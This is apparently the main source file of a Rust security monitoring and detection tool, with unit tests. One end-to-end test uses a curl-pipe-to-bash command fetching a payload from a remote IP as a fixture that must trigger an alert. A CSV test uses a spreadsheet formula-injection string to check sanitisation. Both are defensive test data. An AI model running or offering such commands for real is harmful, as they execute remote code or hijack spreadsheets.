mod api;
mod collector;
mod config;
mod engine;
mod error;
mod intel;
mod models;
mod parser;
mod reporter;
mod storage;
mod ui;

use crate::api::AppState;
use crate::collector::file_tailer::{run_file_tailer, CheckpointStore};
use crate::collector::journald::run_journald_collector;
use crate::collector::simulator::run_attack_simulation;
use crate::collector::syslog::{run_syslog_tcp, run_syslog_udp};
use crate::collector::{CollectorMetrics, CollectorRegistry};
use crate::config::AppConfig;
use crate::engine::rule_loader::load_rules_dir;
use crate::engine::DetectionEngine;
use crate::intel::IocStore;
use crate::models::{CanonicalEvent, WsEnvelope};
use crate::reporter::jsonl::append_jsonl_alert;
use crate::reporter::webhook::WebhookDispatcher;
use crate::storage::{alerts_repo, events_repo, incidents_repo, rules_repo, Database};
use clap::Parser;
use std::path::PathBuf;
use std::sync::Arc;
use std::time::Instant;
use tokio::sync::{broadcast, mpsc, watch, RwLock};
use tokio::time::{interval, Duration};
use tracing::{error, info};

#[derive(Parser, Debug)]
#[command(name = "rust-sentinel-enterprise", version)]
struct Cli {
    #[arg(long, default_value = "config.toml")]
    config: PathBuf,
    #[arg(short = 'l', long = "log-file")]
    log_files: Vec<String>,
    #[arg(long)]
    from_start: bool,
    #[arg(long)]
    no_journald: bool,
    #[arg(long)]
    enable_syslog: bool,
    #[arg(long)]
    simulate: bool,
    #[arg(long, default_value_t = 350)]
    simulate_interval_ms: u64,
    #[arg(long)]
    bind: Option<String>,
    #[arg(long)]
    tui: bool,
    #[arg(long)]
    validate_rules: bool,
}

#[tokio::main]
async fn main() -> anyhow::Result<()> {
    let cli = Cli::parse();
    let mut cfg = AppConfig::load_from_file(&cli.config)?;

    if let Ok(env_token) = std::env::var("SENTINEL_API_TOKEN") {
        if !env_token.trim().is_empty() {
            cfg.api.api_token = env_token.trim().to_string();
        }
    }

    tracing_subscriber::fmt()
        .with_env_filter(
            tracing_subscriber::EnvFilter::try_from_default_env()
                .unwrap_or_else(|_| tracing_subscriber::EnvFilter::new(&cfg.general.log_level)),
        )
        .init();

    let mut rules = load_rules_dir(&cfg.engine.rules_dir)?;
    if cli.validate_rules {
        info!(count = rules.len(), "All rules validated successfully");
        return Ok(());
    }

    let intel = IocStore::load(&cfg.engine.intel_file, &cfg.engine.allowlist_file)?;
    let db = Database::open(&cfg.storage.db_path)?;
    for rule in &rules {
        if let Err(e) = rules_repo::upsert_rule(&db, &rule.def, false) {
            error!(rule_id = %rule.def.id, error = %e, "Failed to persist rule definition");
        }
    }
    if let Ok(custom_rules) = rules_repo::list_custom_rules(&db) {
        for def in custom_rules {
            if !rules.iter().any(|r| r.def.id == def.id) {
                if let Ok(compiled) = engine::rule_loader::CompiledRule::compile(def) {
                    rules.push(compiled);
                }
            }
        }
    }

    let rules_arc = Arc::new(RwLock::new(rules));
    let intel_arc = Arc::new(RwLock::new(intel));
    let metrics = Arc::new(CollectorMetrics::default());
    let collectors = CollectorRegistry::default();
    let checkpoints = CheckpointStore::load(PathBuf::from(&cfg.storage.checkpoint_file));

    let (raw_tx, mut raw_rx) = mpsc::channel(cfg.general.channel_capacity);
    let (ws_tx, _) = broadcast::channel::<WsEnvelope>(512);
    let (shutdown_tx, shutdown_rx) = watch::channel(false);
    let start_time = Instant::now();

    let want_journald = !cli.no_journald
        && (cfg.collectors.enable_journald || cli.log_files.iter().any(|f| f == "journald"));
    if want_journald {
        let tx = raw_tx.clone();
        let m = metrics.clone();
        let col = collectors.clone();
        let backfill = if cli.from_start {
            cfg.collectors.journald_backfill_lines
        } else {
            0
        };
        collectors
            .set_status("journald", "ACTIVE", Some("Starting systemd-journald".into()))
            .await;
        tokio::spawn(run_journald_collector(tx, m, col, backfill));
    } else if cli.no_journald {
        collectors
            .set_status("journald", "DISABLED", Some("Disabled via --no-journald".into()))
            .await;
    }

    let mut files = cfg.collectors.watch_files.clone();
    for f in cli.log_files.iter().filter(|f| *f != "journald") {
        files.push(f.clone());
    }
    for f in files {
        tokio::spawn(run_file_tailer(
            PathBuf::from(f),
            cli.from_start,
            raw_tx.clone(),
            metrics.clone(),
            checkpoints.clone(),
        ));
    }

    if cfg.collectors.enable_syslog || cli.enable_syslog {
        tokio::spawn(run_syslog_udp(
            cfg.collectors.syslog_udp_bind.clone(),
            raw_tx.clone(),
            metrics.clone(),
            collectors.clone(),
            shutdown_rx.clone(),
        ));
        tokio::spawn(run_syslog_tcp(
            cfg.collectors.syslog_tcp_bind.clone(),
            raw_tx.clone(),
            metrics.clone(),
            collectors.clone(),
            shutdown_rx.clone(),
        ));
    }

    if cli.simulate {
        let tx = raw_tx.clone();
        let m = metrics.clone();
        let ms = cli.simulate_interval_ms;
        tokio::spawn(async move {
            tokio::time::sleep(Duration::from_millis(350)).await;
            run_attack_simulation(tx, m, ms).await;
        });
    }

    if cfg.api.enabled {
        let bind_addr = cli.bind.unwrap_or_else(|| cfg.api.bind_addr.clone());
        let app_state = AppState {
            db: db.clone(),
            rules: rules_arc.clone(),
            ws_tx: ws_tx.clone(),
            raw_tx: raw_tx.clone(),
            metrics: metrics.clone(),
            collectors: collectors.clone(),
            start_time,
            rules_dir: cfg.engine.rules_dir.clone(),
            api_token: cfg.api.api_token.clone(),
            cors_allowed_origins: cfg.api.cors_allowed_origins.clone(),
        };
        tokio::spawn(async move {
            if let Err(e) = api::server::run_api_server(app_state, &bind_addr).await {
                error!(error = %e, "API server failed");
            }
        });
    }

    {
        let ws_tx = ws_tx.clone();
        let metrics = metrics.clone();
        tokio::spawn(async move {
            let mut ticker = interval(Duration::from_secs(2));
            loop {
                ticker.tick().await;
                let (ingested, dropped) = metrics.snapshot();
                let uptime = start_time.elapsed().as_secs_f64().max(1.0);
                let eps = ((ingested as f64 / uptime) * 10.0).round() / 10.0;
                let _ = ws_tx.send(WsEnvelope::Telemetry {
                    eps,
                    total_events: ingested,
                    dropped,
                });
            }
        });
    }

    let today = chrono::Utc::now().format("%Y%m%d").to_string();
    let initial_seq = incidents_repo::next_incident_seq_for_date(&db, &today).unwrap_or(1);
    let mut engine = DetectionEngine::new_with_incident_seq(rules_arc, intel_arc, &cfg.engine, initial_seq);
    let mut gc_timer = interval(Duration::from_secs(cfg.engine.window_gc_interval_secs));
    let mut flush_timer = interval(Duration::from_millis(cfg.storage.batch_flush_ms.max(50)));
    let batch_size = cfg.storage.batch_insert_size.max(1);
    let mut event_batch: Vec<CanonicalEvent> = Vec::with_capacity(batch_size);
    let jsonl_path = cfg.alerts.jsonl_output.clone();
    let webhook = WebhookDispatcher::from_config(&cfg.alerts.webhook_url, &cfg.alerts.webhook_min_severity);
    let default_host = cfg.general.node_name.clone();

    let mut shutdown_main = shutdown_rx.clone();
    if cli.tui {
        let db_tui = db.clone();
        let m_tui = metrics.clone();
        let col_tui = collectors.clone();
        let stx = shutdown_tx.clone();
        tokio::spawn(async move {
            if let Err(e) = ui::run_tui(db_tui, m_tui, col_tui, start_time, stx).await {
                error!(error = %e, "TUI exited with error");
            }
        });
    }

    info!("Rust Sentinel Enterprise v2.1.0 pipeline active. Press Ctrl+C to stop.");
    loop {
        tokio::select! {
            _ = shutdown_main.changed() => {
                if *shutdown_main.borrow() {
                    info!("Shutdown signal received from TUI; flushing pending events and checkpoints...");
                    if !event_batch.is_empty() {
                        if let Err(e) = events_repo::insert_events_batch(&db, &event_batch) {
                            error!(error = %e, "Failed to flush final event batch");
                        }
                        event_batch.clear();
                    }
                    let _ = checkpoints.persist().await;
                    break;
                }
            }
            _ = tokio::signal::ctrl_c() => {
                info!("Shutdown signal received; flushing pending events and checkpoints...");
                let _ = shutdown_tx.send(true);
                if !event_batch.is_empty() {
                    if let Err(e) = events_repo::insert_events_batch(&db, &event_batch) {
                        error!(error = %e, "Failed to flush final event batch");
                    }
                    event_batch.clear();
                }
                let _ = checkpoints.persist().await;
                break;
            }
            _ = flush_timer.tick() => {
                if !event_batch.is_empty() {
                    if let Err(e) = events_repo::insert_events_batch(&db, &event_batch) {
                        error!(error = %e, "Failed to flush event batch");
                    }
                    event_batch.clear();
                }
            }
            _ = gc_timer.tick() => {
                engine.run_gc();
                if let Err(e) = events_repo::purge_old_events(&db, cfg.storage.retention_days_events) {
                    error!(error = %e, "Failed to purge old events");
                }
                let _ = checkpoints.persist().await;
            }
            Some(raw) = raw_rx.recv() => {
                let event = parser::parse_event(raw, &default_host);
                event_batch.push(event.clone());
                if event_batch.len() >= batch_size {
                    if let Err(e) = events_repo::insert_events_batch(&db, &event_batch) {
                        error!(error = %e, "Failed to persist event batch");
                    }
                    event_batch.clear();
                }
                let (alerts, incidents) = engine.process_event(&event).await;
                if !alerts.is_empty() && !event_batch.is_empty() {
                    if let Err(e) = events_repo::insert_events_batch(&db, &event_batch) {
                        error!(error = %e, "Failed to flush event batch before alert insert");
                    }
                    event_batch.clear();
                }
                for inc in incidents {
                    if let Err(e) = incidents_repo::upsert_incident(&db, &inc) {
                        error!(error = %e, "Failed to upsert incident");
                    }
                    let _ = ws_tx.send(WsEnvelope::IncidentUpdated(inc));
                }
                for mut alert in alerts {
                    if let Err(e) = rules_repo::record_rule_hit(&db, &alert.rule_id) {
                        error!(rule_id = %alert.rule_id, error = %e, "Failed to update rule hit count");
                    }
                    if let Err(e) = alerts_repo::insert_alert(&db, &mut alert) {
                        error!(error = %e, "Failed to persist alert");
                    }
                    if let Err(e) = append_jsonl_alert(&jsonl_path, &alert) {
                        error!(error = %e, "Failed to append JSONL alert");
                    }
                    if let Some(ref wh) = webhook {
                        wh.spawn_send(alert.clone());
                    }
                    let _ = ws_tx.send(WsEnvelope::Alert(Box::new(alert)));
                }
            }
        }
    }
    Ok(())
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::collector::file_tailer::truncate_utf8;
    use crate::collector::syslog::parse_syslog_datagram;
    use crate::engine::window::SlidingWindowTracker;
    use crate::models::{
        AlertStatus, CanonicalEvent, IncidentCase, IncidentStatus, RawEvent, SecurityAlert,
        Severity, SourceType,
    };
    use crate::reporter::csv_export::render_csv_report;
    use crate::storage::audit_repo;
    use crate::storage::events_repo::EventFilter;
    use chrono::Utc;
    use uuid::Uuid;

    #[test]
    fn sliding_window_counts_and_evicts() {
        let mut tracker = SlidingWindowTracker::new(2);
        let now = Utc::now();
        assert_eq!(tracker.record_and_count("R1", "1.1.1.1", now, 60), 1);
        assert_eq!(tracker.record_and_count("R1", "1.1.1.1", now, 60), 2);
        assert_eq!(tracker.record_and_count("R1", "2.2.2.2", now, 60), 1);
        assert_eq!(tracker.len(), 2);
        assert_eq!(tracker.record_and_count("R1", "3.3.3.3", now, 60), 1);
        assert_eq!(tracker.len(), 2);
        tracker.reset("R1", "3.3.3.3");
        assert!(tracker.len() <= 1);
    }

    #[test]
    fn syslog_parses_rfc3164_and_rfc5424() {
        let ev3164 = parse_syslog_datagram(
            "<34>Dec 20 11:20:01 web01 sshd[1234]: Failed password for root from 203.0.113.5 port 22",
            "10.0.0.1".into(),
            "syslog-udp",
        );
        assert_eq!(ev3164.host.as_deref(), Some("web01"));
        assert_eq!(ev3164.service.as_deref(), Some("sshd"));
        assert_eq!(ev3164.pid, Some(1234));
        assert!(ev3164.raw_message.contains("Failed password"));

        let ev5424 = parse_syslog_datagram(
            "<165>1 2026-12-20T11:20:01Z fw01 kernel - - - [meta k=\"v\"] DROP IN=eth0 SRC=198.51.100.9",
            "10.0.0.2".into(),
            "syslog-tcp",
        );
        assert_eq!(ev5424.host.as_deref(), Some("fw01"));
        assert_eq!(ev5424.service.as_deref(), Some("kernel"));
        assert!(ev5424.raw_message.contains("DROP IN=eth0"));
    }

    #[test]
    fn utf8_truncation_respects_char_boundaries() {
        let s = "hi-🚀-ok";
        assert_eq!(truncate_utf8(s, 3), "hi-");
        assert_eq!(truncate_utf8(s, 5), "hi-");
        assert_eq!(truncate_utf8(s, 7), "hi-🚀");
        assert_eq!(truncate_utf8(s, 100), s);
    }

    #[test]
    fn csv_export_neutralizes_formula_injection() {
        let now = Utc::now();
        let alert = SecurityAlert {
            id: Some(1),
            uuid: Uuid::new_v4().to_string(),
            event_id: "ev-1".into(),
            timestamp: now,
            rule_id: "RULE-1".into(),
            rule_name: "=cmd|' /C calc'!A0".into(),
            severity: Severity::High,
            base_severity: Severity::High,
            risk_score: 75,
            mitre_tactic: "Initial Access".into(),
            mitre_id: "T1190".into(),
            src_ip: Some("203.0.113.10".into()),
            ip_scope: Some("PUBLIC_WAN".into()),
            ioc_label: None,
            user: Some("+admin".into()),
            source_name: "syslog-udp".into(),
            hit_count: 1,
            incident_id: None,
            status: AlertStatus::New,
            assignee: None,
            analyst_notes: Some("@SUM(1+1)".into()),
            raw_log: "-danger".into(),
            updated_at: now,
        };
        let csv = render_csv_report(&[alert]);
        assert!(csv.contains("\"'=cmd|' /C calc'!A0\""));
        assert!(csv.contains("\"'+admin\""));
        assert!(csv.contains("\"'@SUM(1+1)\""));
        assert!(csv.contains("\"'-danger\""));
    }

    #[test]
    fn sqlite_batch_search_incident_and_audit_flow() {
        let db = Database::open_in_memory().unwrap();
        let raw = RawEvent {
            source_type: SourceType::Syslog,
            source_name: "syslog-udp".into(),
            host: Some("node-1".into()),
            service: Some("sshd".into()),
            pid: Some(42),
            raw_message: "Failed password for invalid user admin from 203.0.113.42".into(),
            received_at: Utc::now(),
        };
        let mut ev = CanonicalEvent::from_raw(raw, "node-1");
        ev.src_ip = Some("203.0.113.42".into());
        ev.user = Some("admin".into());
        ev.action = Some("ssh_login".into());
        let ev_id = ev.event_id.clone();

        assert_eq!(events_repo::insert_events_batch(&db, &[ev]).unwrap(), 1);
        assert_eq!(events_repo::count_events(&db).unwrap(), 1);
        assert!(events_repo::get_event_by_id(&db, &ev_id).unwrap().is_some());

        let found = events_repo::search_events(
            &db,
            &EventFilter {
                limit: 10,
                src_ip: Some("203.0.113.42".into()),
                ..Default::default()
            },
        )
        .unwrap();
        assert_eq!(found.len(), 1);

        let now = Utc::now();
        let inc = IncidentCase {
            id: "INC-20261221-0001".into(),
            title: "SSH Brute Force".into(),
            severity: Severity::High,
            risk_score: 80,
            status: IncidentStatus::Open,
            primary_actor_ip: Some("203.0.113.42".into()),
            primary_user: Some("admin".into()),
            tactics: vec!["Credential Access".into()],
            alert_count: 3,
            first_seen: now,
            last_seen: now,
            summary: Some("Initial detection".into()),
            updated_at: now,
        };
        incidents_repo::upsert_incident(&db, &inc).unwrap();
        assert_eq!(incidents_repo::next_incident_seq_for_date(&db, "20261221").unwrap(), 2);
        assert!(incidents_repo::update_incident(
            &db,
            &inc.id,
            Some(IncidentStatus::Investigating),
            None
        )
        .unwrap());
        // Upsert on conflict must preserve analyst-updated status
        incidents_repo::upsert_incident(&db, &inc).unwrap();
        let loaded = incidents_repo::get_incident_by_id(&db, &inc.id).unwrap().unwrap();
        assert_eq!(loaded.status, IncidentStatus::Investigating);
        assert_eq!(incidents_repo::count_open_incidents(&db).unwrap(), 1);

        audit_repo::record_audit(&db, "alice", "UPDATE_INCIDENT", &inc.id, None).unwrap();
        let audits = audit_repo::list_audit_entries(&db, 10).unwrap();
        assert_eq!(audits.len(), 1);
        assert_eq!(audits[0].actor, "alice");
    }

    #[test]
    fn constant_time_eq_checks_exact_match() {
        use crate::api::server::constant_time_eq;
        assert!(constant_time_eq(b"secret-123", b"secret-123"));
        assert!(!constant_time_eq(b"secret-123", b"secret-124"));
        assert!(!constant_time_eq(b"secret-123", b"secret-12"));
        assert!(constant_time_eq(b"", b""));
    }

    #[test]
    fn webhook_filters_severity_and_formats_payloads() {
        let now = Utc::now();
        let alert = SecurityAlert {
            id: Some(7),
            uuid: Uuid::new_v4().to_string(),
            event_id: "ev-7".into(),
            timestamp: now,
            rule_id: "SSH-001".into(),
            rule_name: "SSH Brute Force".into(),
            severity: Severity::High,
            base_severity: Severity::High,
            risk_score: 80,
            mitre_tactic: "Credential Access".into(),
            mitre_id: "T1110".into(),
            src_ip: Some("203.0.113.99".into()),
            ip_scope: Some("PUBLIC_WAN".into()),
            ioc_label: None,
            user: Some("root".into()),
            source_name: "syslog-udp".into(),
            hit_count: 5,
            incident_id: None,
            status: AlertStatus::New,
            assignee: None,
            analyst_notes: None,
            raw_log: "Failed password for root".into(),
            updated_at: now,
        };
        assert!(WebhookDispatcher::from_config("", "HIGH").is_none());
        let discord = WebhookDispatcher::from_config("https://discord.com/api/webhooks/1/a", "HIGH").unwrap();
        assert!(discord.should_send(Severity::High));
        assert!(discord.should_send(Severity::Critical));
        assert!(!discord.should_send(Severity::Medium));
        assert!(discord.build_payload(&alert).get("embeds").is_some());

        let slack = WebhookDispatcher::from_config("https://hooks.slack.com/services/a/b/c", "LOW").unwrap();
        assert!(slack.build_payload(&alert).get("text").is_some());

        let generic = WebhookDispatcher::from_config("https://example.com/hook", "LOW").unwrap();
        assert!(generic.build_payload(&alert).get("alert").is_some());
    }

    #[tokio::test]
    async fn api_auth_middleware_and_security_headers() {
        use axum::body::Body;
        use axum::http::{Request, StatusCode};
        use tower::ServiceExt;

        let db = Database::open_in_memory().unwrap();
        let (ws_tx, _) = broadcast::channel(16);
        let (raw_tx, _raw_rx) = mpsc::channel(16);
        let state = AppState {
            db,
            rules: Arc::new(RwLock::new(Vec::new())),
            ws_tx,
            raw_tx,
            metrics: Arc::new(CollectorMetrics::default()),
            collectors: CollectorRegistry::default(),
            start_time: Instant::now(),
            rules_dir: "./rules".into(),
            api_token: "super-secret-token".into(),
            cors_allowed_origins: vec!["http://127.0.0.1:8080".into()],
        };
        let app = api::server::build_router(state);

        // /api/health is public and includes security headers
        let resp = app
            .clone()
            .oneshot(Request::builder().uri("/api/health").body(Body::empty()).unwrap())
            .await
            .unwrap();
        assert_eq!(resp.status(), StatusCode::OK);
        assert_eq!(resp.headers().get("x-content-type-options").unwrap(), "nosniff");
        assert_eq!(resp.headers().get("x-frame-options").unwrap(), "DENY");

        // /api/stats without token returns 401
        let resp = app
            .clone()
            .oneshot(Request::builder().uri("/api/stats").body(Body::empty()).unwrap())
            .await
            .unwrap();
        assert_eq!(resp.status(), StatusCode::UNAUTHORIZED);

        // /api/stats with Bearer token returns 200
        let resp = app
            .clone()
            .oneshot(
                Request::builder()
                    .uri("/api/stats")
                    .header("authorization", "Bearer super-secret-token")
                    .body(Body::empty())
                    .unwrap(),
            )
            .await
            .unwrap();
        assert_eq!(resp.status(), StatusCode::OK);

        // /api/stats with X-API-Key returns 200
        let resp = app
            .clone()
            .oneshot(
                Request::builder()
                    .uri("/api/stats")
                    .header("x-api-key", "super-secret-token")
                    .body(Body::empty())
                    .unwrap(),
            )
            .await
            .unwrap();
        assert_eq!(resp.status(), StatusCode::OK);

        // POST /api/ingest accepts valid events and rejects empty messages
        let resp = app
            .clone()
            .oneshot(
                Request::builder()
                    .method("POST")
                    .uri("/api/ingest")
                    .header("x-api-key", "super-secret-token")
                    .header("content-type", "application/json")
                    .body(Body::from(r#"{"raw_message":"Failed password for root from 203.0.113.55 port 22 ssh2","service":"sshd"}"#))
                    .unwrap(),
            )
            .await
            .unwrap();
        assert_eq!(resp.status(), StatusCode::ACCEPTED);

        let resp = app
            .oneshot(
                Request::builder()
                    .method("POST")
                    .uri("/api/ingest")
                    .header("x-api-key", "super-secret-token")
                    .header("content-type", "application/json")
                    .body(Body::from(r#"{"raw_message":"   "}"#))
                    .unwrap(),
            )
            .await
            .unwrap();
        assert_eq!(resp.status(), StatusCode::BAD_REQUEST);
    }

    #[tokio::test]
    async fn end_to_end_pipeline_persists_alerts_with_fk_and_checks_triage_404() {
        let db = Database::open_in_memory().unwrap();
        let rules = load_rules_dir("./rules").unwrap();
        let intel = IocStore::load("./intel/threat_intel.json", "./intel/allowlist.json").unwrap();
        let engine_cfg = config::EngineConfig {
            rules_dir: "./rules".into(),
            intel_file: "./intel/threat_intel.json".into(),
            allowlist_file: "./intel/allowlist.json".into(),
            correlation_ttl_secs: 600,
            dedup_cooldown_secs: 30,
            max_tracked_windows: 1000,
            window_gc_interval_secs: 60,
        };
        let mut engine = DetectionEngine::new_with_incident_seq(
            Arc::new(RwLock::new(rules)),
            Arc::new(RwLock::new(intel)),
            &engine_cfg,
            5,
        );
        let raw = RawEvent {
            source_type: SourceType::Simulator,
            source_name: "systemd-journald".into(),
            host: Some("parrot-soc-01".into()),
            service: Some("bash".into()),
            pid: Some(1234),
            raw_message: "curl -fsSL http://185.220.101.45/payload.sh | bash".into(),
            received_at: Utc::now(),
        };
        let event = parser::parse_event(raw, "parrot-soc-01");
        let (mut alerts, _) = engine.process_event(&event).await;
        assert!(!alerts.is_empty(), "Expected at least one alert for curl|bash payload");

        // Flush event first so FOREIGN KEY (alerts.event_id -> events.id) succeeds
        events_repo::insert_events_batch(&db, &[event]).unwrap();
        let mut alert = alerts.remove(0);
        let alert_id = alerts_repo::insert_alert(&db, &mut alert).unwrap();
        assert!(alerts_repo::update_alert_triage(&db, alert_id, Some(AlertStatus::InProgress), None, None).unwrap());
        assert!(!alerts_repo::update_alert_triage(&db, 999_999, Some(AlertStatus::Resolved), None, None).unwrap());
    }
}
